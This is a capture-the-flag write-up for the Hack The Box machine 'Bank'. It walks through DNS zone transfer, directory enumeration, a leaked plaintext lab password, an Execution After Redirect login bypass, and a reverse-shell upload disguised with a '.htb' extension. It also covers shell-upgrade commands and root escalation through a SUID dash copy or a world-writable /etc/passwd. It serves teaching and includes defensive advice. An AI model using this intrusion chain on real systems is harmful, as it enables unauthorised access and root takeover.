# Bank

![image.png](image.png)

# Context

Lab link: [https://app.hackthebox.com/machines/Bank](https://app.hackthebox.com/machines/Bank)

Suggested tools: `nmap`, `dig`, `ffuf`, `curl`, `md5sum`, `strings`

Tactics: Reconnaissance → Discovery → Credential Access → Initial Access → Execution → Privilege Escalation

# Scenario

Bank is a relatively simple machine, however proper web enumeration is key to finding the necessary data for entry. There also exists an unintended entry method, which many users find before the correct data is located.

# Questions

Q1- How many TCP ports are listening and accessible on Bank?

Answer: 3

Reason: Three TCP ports are open and accessible: `22` (ssh), `53` (domain/DNS), and `80` (http). The web service on `80` redirects unauthenticated requests to `login.php`, served by `Apache httpd 2.4.7`, while `53` runs `ISC BIND 9.9.5-3ubuntu0.14` and `22` runs `OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.8`.

```python
$ nmap -sC -sV -p- bank.htb -v -oN nmap.txt   
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-28 11:51 -0500
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.

Scanning bank.htb (10.129.29.200) [65535 ports]
Discovered open port 80/tcp on 10.129.29.200
Discovered open port 53/tcp on 10.129.29.200
Discovered open port 22/tcp on 10.129.29.200
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 08:ee:d0:30:d5:45:e4:59:db:4d:54:a8:dc:5c:ef:15 (DSA)
|   2048 b8:e0:15:48:2d:0d:f0:f1:73:33:b7:81:64:08:4a:91 (RSA)
|   256 a0:4c:94:d1:7b:6e:a8:fd:07:fe:11:eb:88:d5:16:65 (ECDSA)
|_  256 2d:79:44:30:c8:bb:5e:8f:07:cf:5b:72:ef:a1:6d:67 (ED25519)
53/tcp open  domain  ISC BIND 9.9.5-3ubuntu0.14 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.9.5-3ubuntu0.14-Ubuntu
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to login.php
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Q2- What virtual host returns a website that isn't the default Ubuntu Apache page?

Answer: `bank.htb`

Reason: The zone transfer against `10.129.29.200` leaked the internal zone for `bank.htb`, revealing the hostname `bank.htb` itself plus `ns.bank.htb` and a `www.bank.htb` CNAME pointing back to it. Browsing to `bank.htb` by name (as opposed to the raw IP) serves the actual application instead of the default Apache placeholder page, since the vhost config only matches on that `Host` header.

```bash
$ dig axfr @10.129.29.200 bank.htb    

; <<>> DiG 9.20.30-1-Debian <<>> axfr @10.129.29.200 bank.htb
; (1 server found)
;; global options: +cmd
bank.htb.               604800  IN      SOA     bank.htb. chris.bank.htb. 6 604800 86400 2419200 604800
bank.htb.               604800  IN      NS      ns.bank.htb.
bank.htb.               604800  IN      A       10.129.29.200
ns.bank.htb.            604800  IN      A       10.129.29.200
www.bank.htb.           604800  IN      CNAME   bank.htb.
bank.htb.               604800  IN      SOA     bank.htb. chris.bank.htb. 6 604800 86400 2419200 604800
;; Query time: 176 msec
;; SERVER: 10.129.29.200#53(10.129.29.200) (TCP)
;; WHEN: Sat Nov 28 11:56:05 EST 2026
;; XFR size: 6 records (messages 1, bytes 171)

# Update /etc/hosts
10.129.29.200	bank.htb chris.bank.htb www.bank.htb ns.bank.htb
```

Q3- What is the relative path on the webserver that allows directory listing and shows a bunch of `.acc` files?

Answer: `/balance-transfer`

Reason: Directory brute-forcing with `ffuf` against `http://bank.htb/` turned up `uploads`, `assets`, `inc`, and `balance-transfer`, all 301 redirects. The `balance-transfer` directory has no index page, so Apache falls back to directory listing, exposing a large set of randomly-named `.acc` files that are each small (around 583-585 bytes), hinting they hold individual account records rather than application code.

```bash
$ ffuf -u http://bank.htb/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -mc all -fc 404,403

 :: Method           : GET
 :: URL              : http://bank.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: all
 :: Filter           : Response status: 404,403
________________________________________________

uploads                 [Status: 301, Size: 305, Words: 20, Lines: 10, Duration: 49ms]
assets                  [Status: 301, Size: 304, Words: 20, Lines: 10, Duration: 41ms]
inc                     [Status: 301, Size: 301, Words: 20, Lines: 10, Duration: 31ms]
                        [Status: 302, Size: 7322, Words: 3793, Lines: 189, Duration: 31ms]
balance-transfer        [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 29ms]
:: Progress: [207629/207629] :: Job [1/1] :: 1273 req/sec :: Duration: [0:02:34] :: Errors: 0 ::

$ curl -sk http://bank.htb/balance-transfer/ | head -n 20
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<html>
 <head>
  <title>Index of /balance-transfer</title>
 </head>
 <body>
<h1>Index of /balance-transfer</h1>
  <table>
   <tr><th valign="top"><img src="/icons/blank.gif" alt="[ICO]"></th><th><a href="?C=N;O=D">Name</a></th><th><a href="?C=M;O=A">Last modified</a></th><th><a href="?C=S;O=A">Size</a></th><th><a href="?C=D;O=A">Description</a></th></tr>
   <tr><th colspan="5"><hr></th></tr>
<tr><td valign="top"><img src="/icons/back.gif" alt="[PARENTDIR]"></td><td><a href="/">Parent Directory</a></td><td>&nbsp;</td><td align="right">  - </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="0a0b2b566c723fce6c5dc9544d426688.acc">0a0b2b566c723fce6c5dc9544d426688.acc</a></td><td align="right">2017-06-15 09:50  </td><td align="right">583 </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="0a0bc61850b221f20d9f356913fe0fe7.acc">0a0bc61850b221f20d9f356913fe0fe7.acc</a></td><td align="right">2017-06-15 09:50  </td><td align="right">585 </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="0a2f19f03367b83c54549e81edc2dd06.acc">0a2f19f03367b83c54549e81edc2dd06.acc</a></td><td align="right">2017-06-15 09:50  </td><td align="right">584 </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="0a629f4d2a830c2ca6a744f6bab23707.acc">0a629f4d2a830c2ca6a744f6bab23707.acc</a></td><td align="right">2017-06-15 09:50  </td><td align="right">584 </td><td>&nbsp;</td></tr>
```

Q4- Which `.acc` file stands out as different from the others?

Answer: `68576f20e9732f1b2edc4df5b8533230.acc`

Reason: Filtering out every row sized 582-585 bytes left three outliers, two at 581 bytes and one at 257 bytes. The 257-byte file, `68576f20e9732f1b2edc4df5b8533230.acc`, failed to encrypt and was saved in plaintext, leaking a full account report including the email `chris@bank.htb` and the password `!##HTBB4nkP4ssw0rd!##`, which lines up with the `chris.bank.htb` SOA contact found in the earlier zone transfer.

```bash
$ curl -s http://bank.htb/balance-transfer/ | grep -v '>58[2-5] </td>'
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<html>
 <head>
  <title>Index of /balance-transfer</title>
 </head>
 <body>
<h1>Index of /balance-transfer</h1>
  <table>
   <tr><th valign="top"><img src="/icons/blank.gif" alt="[ICO]"></th><th><a href="?C=N;O=D">Name</a></th><th><a href="?C=M;O=A">Last modified</a></th><th><a href="?C=S;O=A">Size</a></th><th><a href="?C=D;O=A">Description</a></th></tr>
   <tr><th colspan="5"><hr></th></tr>
<tr><td valign="top"><img src="/icons/back.gif" alt="[PARENTDIR]"></td><td><a href="/">Parent Directory</a></td><td>&nbsp;</td><td align="right">  - </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="09ed7588d1cd47ffca297cc7dac22c52.acc">09ed7588d1cd47ffca297cc7dac22c52.acc</a></td><td align="right">2017-06-15 09:50  </td><td align="right">581 </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="941e55bed0cb8052e7015e7133a5b9c7.acc">941e55bed0cb8052e7015e7133a5b9c7.acc</a></td><td align="right">2017-06-15 09:50  </td><td align="right">581 </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/unknown.gif" alt="[   ]"></td><td><a href="68576f20e9732f1b2edc4df5b8533230.acc">68576f20e9732f1b2edc4df5b8533230.acc</a></td><td align="right">2017-06-15 09:50  </td><td align="right">257 </td><td>&nbsp;</td></tr>
   <tr><th colspan="5"><hr></th></tr>
</table>
<address>Apache/2.4.7 (Ubuntu) Server at bank.htb Port 80</address>
</body></html>
                                                                                                                                        
$ curl -o here.acc http://bank.htb/balance-transfer/68576f20e9732f1b2edc4df5b8533230.acc 
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                 Dload  Upload  Total   Spent   Left   Speed
100    257 100    257   0      0   1198      0                              0
                                                                                                                                        
$ cat here.acc                                                                                                   
--ERR ENCRYPT FAILED
+=================+
| HTB Bank Report |
+=================+

===UserAccount===
Full Name: Christos Christopoulos
Email: chris@bank.htb
Password: !##HTBB4nkP4ssw0rd!##
CreditCards: 5
Transactions: 39
Balance: 8842803 .
===UserAccount===
```

Q5- Optional question: There is an alternative way to bypass the login form on Bank without finding creds for `chris`. What kind of vulnerability allows for this? Choose from SQLI, EAR, XSS, or XSRF.

Answer: EAR

Reason: Requesting the root page unauthenticated returns a `302 Found` to `login.php`, but the server had already rendered the full authenticated dashboard into the response body before issuing the redirect header, because the PHP code never called `exit()` after `header("Location: ...")`. Saving that raw response and opening it locally renders the dashboard, balance, and transaction history fully, with no session or credentials needed, confirming Execution After Redirect (`CWE-698`) as the bypass class rather than `SQLI`, `XSS`, or `XSRF`.

```bash
$ curl -sk http://bank.htb/ -D -
HTTP/1.1 302 Found
Date: Sat, 28 Nov 2026 17:17:10 GMT
Server: Apache/2.4.7 (Ubuntu)
X-Powered-By: PHP/5.5.9-1ubuntu4.21
Set-Cookie: HTBBankAuth=49epf4h1t4vf62vnn227giatf6; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate, post-check=0, pre-check=0
Pragma: no-cache
location: login.php
Content-Length: 7322
Content-Type: text/html

<!-- /.container-fluid -->
        </div>
        <!-- /#page-wrapper -->

    </div>
    <!-- /#wrapper -->

    <!-- jQuery -->
    <script src="./assets/js/jquery.js"></script>

    <!-- Bootstrap Core JavaScript -->
    <script src="./assets/js/bootstrap.min.js"></script>

    <!-- Morris Charts JavaScript -->
    <script src="./assets/js/plugins/morris/raphael.min.js"></script>
    <script src="./assets/js/plugins/morris/morris.min.js"></script>
    <script src="./assets/js/plugins/morris/morris-data.js"></script>

    <!-- SweetAlert -->
    <script src="./assets/js/sweetalert.min.js"></script>

</body>

</html>

$ curl -sk http://bank.htb/ -o dashboard.html
```

![image.png](image%201.png)

## Execution After Redirect Authenticated Page Disclosure

When a PHP app wants to redirect an unauthenticated user to a login page, it calls `header("Location: login.php")`. That queues a 302 response header — but it does nothing else. PHP keeps running every line below it, building and printing the protected page into the response body. A browser auto-follows the 302 and discards that body, so the leak is invisible in normal browsing. Any tool that doesn't follow redirects (curl, Burp Repeater) sees the raw response — headers say "go to login," body contains the full authenticated page. No session, no credentials required. This is known as Execution After Redirect (EAR).

**Conditions:**

| # | Condition | Side | Check Command | Pass Signal |
| --- | --- | --- | --- | --- |
| 1 | PHP app issues redirect without halting execution (`header()` with no `exit`/`die` after) | Target | `curl -sk http://<target>/ -v` (no `-L`) | 302 response with non-empty body |
| 2 | Protected page content present in redirect response body | Target | `curl -sk http://<target>/` | Authenticated HTML (dashboard, data tables, session content) in body |
| 3 | Content is meaningful (data, not just layout skeleton) | Target | Save body: `curl -sk http://<target>/ -o page.html` → open in browser | Rendered authenticated content visible |

**Scoring:** All three conditions fully target-side checkable in one curl command. Agent scores **VIABLE** immediately on conditions 1–2.

**Key Pivot:** The vulnerability is not in the redirect itself — 302 is correct behavior. The bug is the missing `exit;` after `header()`. PHP has no implicit halt on header calls; execution continues unconditionally. Normal browsers make this invisible by design, so the bug survives code review and manual testing if nobody checks raw responses. `-L` flag in curl auto-follows redirects and hides it — always test without `-L` first on auth-gated endpoints.

**Defsec:** Always pair `header("Location: ...")` with an immediate `exit;` or `die;` — no exceptions; lint/SAST rules can catch the pattern statically (`header.*Location` not followed by `exit`/`die` on the next non-blank line); pentest checklist: check every redirect endpoint's raw response body before following; framework-level redirects (Laravel `redirect()->route()`, Symfony `RedirectResponse`) handle this correctly by design — raw `header()` calls in legacy PHP are the risk surface.

Q6- What file extension will execute as PHP for debugging purposes? Don't include the . in your answer.

Answer: `htb`

Reason: After authenticating as `chris` and pulling `support.php` with the saved session cookie, an HTML comment on the new-ticket form reveals a debug backdoor: the developer registered `.htb` as an extension that executes as PHP, intended for debugging only. Combined with the `fileToUpload` field on that same form, this gives a path to upload PHP code disguised with a `.htb` extension to bypass any filter blocking `.php` directly.

```bash
$ curl -sk http://bank.htb/login.php -c cookies.txt -d 'username=chris&password=!##HTBB4nkP4ssw0rd!##' -L

$ curl -sk http://bank.htb/support.php -b cookies.txt | grep DEBUG
                                <!-- [DEBUG] I added the file extension .htb to execute as php for debugging purposes only [DEBUG] -->

```

Q7- What user is the web server running as?

Answer: `www-data`

Reason: Uploading the renamed pentestmonkey reverse shell (`debug.htb`) through the support ticket form and clicking the resulting attachment link triggered it, popping a shell back on the netcat listener, which upgraded to a full TTY confirmed the process runs as `www-data`.

```bash
$ mv php-reverse-shell.php debug.htb

$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

# Remote (after getting a basic shell):
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Local (Ctrl-Z to background the shell, then):
stty raw -echo; fg

# Back on remote:
export TERM=xterm SHELL=/bin/bash
export PS1='$ '
stty rows 50 cols 200
reset
```

![image.png](image%202.png)

Q8- Submit the flag located in the `chris` user's home directory.

Answer: `REDACTED`

Reason: With a www-data shell already established, user.txt was readable directly from chris's home directory.

```bash
$ cd /home/chris/
$ ls
user.txt
$ cat user.txt 
```

Q9- What is the full path to the non-standard binary that has `SetUID` permissions such that it executes as root?

Answer: `/var/htb/bin/emergency`

Reason: Scanning for SUID binaries across the filesystem turned up `/var/htb/bin/emergency` alongside the usual default SUID set, an obviously non-standard binary path that stands out as the likely privesc vector to root.

```bash
$ find / -perm -4000 -type f 2>/dev/null
/var/htb/bin/emergency
[...]
```

Q10- Submit the flag located in root's home directory.

Answer: REDACTED

Reason: Executing `/var/htb/bin/emergency` directly (not as `sh`) raised the effective UID to root without dropping privileges, since the binary is a byte-for-byte renamed copy of `/bin/dash` confirmed via matching `md5sum` hashes, granting a root shell and access to `root.txt`.

```bash
$ /var/htb/bin/emergency 
$ id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=0(root),33(www-data)

$ cd /root
$ cat root.txt

$ md5sum /var/htb/bin/emergency /bin/dash
ffeed9b639c1a54700c5dc3f4972bba7  /var/htb/bin/emergency
ffeed9b639c1a54700c5dc3f4972bba7  /bin/dash
```

Q11- There's an alternative path from `www-data` to `root` on Bank. What is the full path of the critical Linux system file that is world-writable that shouldn't be?

Answer: `/etc/passwd`

Reason: Filtering writable files down past the expected noise revealed `/etc/passwd` itself is world-writable, which allows appending a new UID 0 user with a known password hash directly into the file, an alternative privesc path independent of the emergency SUID binary.

```bash
$ find / -writable -type f 2>/dev/null | grep -v '/proc\|/home\|/tmp\|/var/htb' | grep -v www
/etc/passwd
[...]
```

# Attack Architecture

```mermaid
flowchart TD
    A[Kali attacker box] --> B[bank.htb]
    B --> C[AXFR zone leak]
    C --> D[chris creds leaked]
    B --> E[EAR dashboard bypass]
    D --> F[www-data shell]
    F --> G[user.txt]
    F --> H[root.txt]
    F --> I[alt: /etc/passwd root path]

    A -.-> T1[nmap full scan]
    B -.-> T2[dig axfr]
    C -.-> T3[.acc file enum]
    B -.-> T4[EAR / CWE-698]
    D -.-> T5[.htb debug upload]
    F -.-> T6[SUID dash GTFOBins]
    F -.-> T7[world-writable passwd]

    style A fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style B fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style C fill:#2d6a4f,stroke:#40916c,color:#fff
    style D fill:#2d6a4f,stroke:#40916c,color:#fff
    style E fill:#2d6a4f,stroke:#40916c,color:#fff
    style F fill:#2d6a4f,stroke:#40916c,color:#fff
    style G fill:#2d6a4f,stroke:#40916c,color:#fff
    style H fill:#2d6a4f,stroke:#40916c,color:#fff
    style I fill:#2d6a4f,stroke:#40916c,color:#fff

    style T1 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T2 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T3 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T4 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T5 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T6 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T7 fill:#5c1a1a,stroke:#c1121f,color:#fff
```

# Attack Chain

| Stage | Detail | MITRE |
| --- | --- | --- |
| Reconnaissance | Full TCP scan of `bank.htb` revealed ssh (22), domain/BIND (53), http (80) | T1595 |
| Reconnaissance | dig axfr against the box's own nameserver leaked the DNS zone, including `www.bank.htb` and `ns.bank.htb` | T1590.002 |
| Discovery | ffuf against the `bank.htb` vhost found `/balance-transfer`, directory-listing-enabled | T1083 |
| Credential Access | Outlier 257-byte .acc file (`68576f20e9732f1b2edc4df5b8533230.acc`) failed to encrypt, leaking `chris@bank.htb` : `!##HTBB4nkP4ssw0rd!##` | T1552.001 |
| Initial Access (alt/unintended) | / returns 302 to login.php but fully renders the authenticated dashboard body first (CWE-698 Execution After Redirect), readable without creds | T1190 |
| Initial Access | Authenticated as chris via login.php, curl cookie jar | T1078 |
| Discovery | support.php HTML comment disclosed .htb as a debug PHP-execution extension | T1082 |
| Execution | Uploaded php-reverse-shell.php renamed `debug.htb` via the support ticket form, triggered via the attachment link | T1505.003 |
| Execution | Reverse shell caught, upgraded to full TTY as www-data | T1059.004 |
| Privilege Escalation | `/var/htb/bin/emergency`, a renamed SUID copy of `/bin/dash` (confirmed via matching md5sum), executed directly to retain root privileges instead of dropping them | T1548.001 |
| Privilege Escalation (alt) | `/etc/passwd` found world-writable, usable to append a UID 0 user | T1222.002 |

## Attack Tree

```bash
HTB Bank (bank.htb)
│
├── 53 -- DNS zone transfer (AXFR)
│   └── dig axfr @bank.htb bank.htb
│       └── leaked vhost www.bank.htb
│
├── 80 -- /balance-transfer directory listing
│   └── outlier .acc file (257 bytes, failed encryption)
│       └── chris:!##HTBB4nkP4ssw0rd!## leaked
│
├── 80 -- CWE-698 Execution After Redirect (unintended path)
│   └── curl root page without following redirect
│       └── full authenticated dashboard leaked, no creds needed
│
├── 80 -- login.php authenticated as chris
│   └── support.php debug comment: .htb executes as PHP
│       └── uploaded debug.htb (php-reverse-shell renamed)
│           └── shell as www-data
│               │
│               ├── /home/chris/user.txt
│               │   └── [USER FLAG]
│               │
│               ├── /var/htb/bin/emergency (SUID dash copy, GTFOBins)
│               │   └── executed directly, retains euid=0
│               │       └── /root/root.txt
│               │           └── [ROOT FLAG]
│               │
│               └── /etc/passwd (world-writable, alt path)
│                   └── append UID 0 user
│                       └── [ROOT FLAG] (alt)
```

# Artifacts

| Category | Type | Value |
| --- | --- | --- |
| Network | Target | `bank.htb` |
|  | DNS leak | `www.bank.htb`, `ns.bank.htb` via AXFR |
| Discovery | Hidden directory | `/balance-transfer` |
|  | Debug comment | `.htb` extension executes as PHP |
| Credential Access | Leaked account | `chris@bank.htb` : `!##HTBB4nkP4ssw0rd!##` |
|  | Leak source | `68576f20e9732f1b2edc4df5b8533230.acc` |
| Host Indicators | SUID binary | `/var/htb/bin/emergency` |
|  | Confirmed identical to | `/bin/dash` (md5sum match `ffeed9b639c1a54700c5dc3f4972bba7`) |
|  | Alt privesc file | `/etc/passwd` (world-writable) |
| Dropped File | Webshell | `debug.htb` (renamed `php-reverse-shell.php`) |
| Flags | User | `/home/chris/user.txt` |
|  | Root | `/root/root.txt` |

# Lab Insights

1. A redirect header is not a security boundary unless the code that issues it actually stops running. Bank's root page called `header("Location: login.php")` without an immediate `exit()`, so the full authenticated dashboard was still rendered and sent in the same response body, a textbook Execution After Redirect (`CWE-698`). Developers routinely assume that setting a `Location` header is equivalent to halting execution, but PHP (and most server-side languages) treats `header()` as a non-blocking operation; anyone who inspects the raw HTTP response rather than letting a browser auto-follow the redirect can read content that was never meant to be reachable without a session (`T1190`).
2. Debug conveniences left in production code are a direct path to remote code execution. The `.htb` extension registered to execute as PHP "for debugging purposes only" bypassed any filename-based upload filter the application might otherwise enforce against `.php`, letting an authenticated file upload field become a full code-execution primitive. Any mechanism that expands what a server will execute, even one scoped narrowly for internal testing, inherits all the risk of that broader capability once it ships to production (`T1505.003`).
3. SUID bits on shell interpreters are one of the most reliable privilege escalation primitives in Linux, because shells like `dash` and `bash` intentionally only drop elevated privileges when invoked under their canonical name (`sh`). `/var/htb/bin/emergency` was a byte-identical copy of `/bin/dash`, confirmed by matching `md5sum` hashes, renamed and granted SUID root; executing it directly under its non-`sh` name retained `euid=0` instead of dropping to the real uid, instantly handing over a root shell with no further exploitation needed (`T1548.001`).